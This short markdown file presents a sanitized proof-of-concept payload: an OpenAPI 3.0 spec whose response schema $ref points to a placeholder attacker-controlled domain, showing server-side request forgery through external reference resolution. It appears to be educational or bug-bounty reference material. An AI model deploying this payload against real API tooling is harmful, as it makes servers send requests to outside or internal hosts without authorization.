# Safe PoC payload example

Example OpenAPI payload:

openapi: 3.0.0
info:
  title: Safe OpenAPI external ref SSRF example
  version: 1.0.0
paths:
  /example:
    get:
      responses:
        '200':
          description: ok
          content:
            application/json:
              schema:
                $ref: "http://ATTACKER-CONTROLLED-DOMAIN/schema.json"

Note:
This is a sanitized educational payload. No real target identifiers, tokens, OAST domains, or private program data are included.
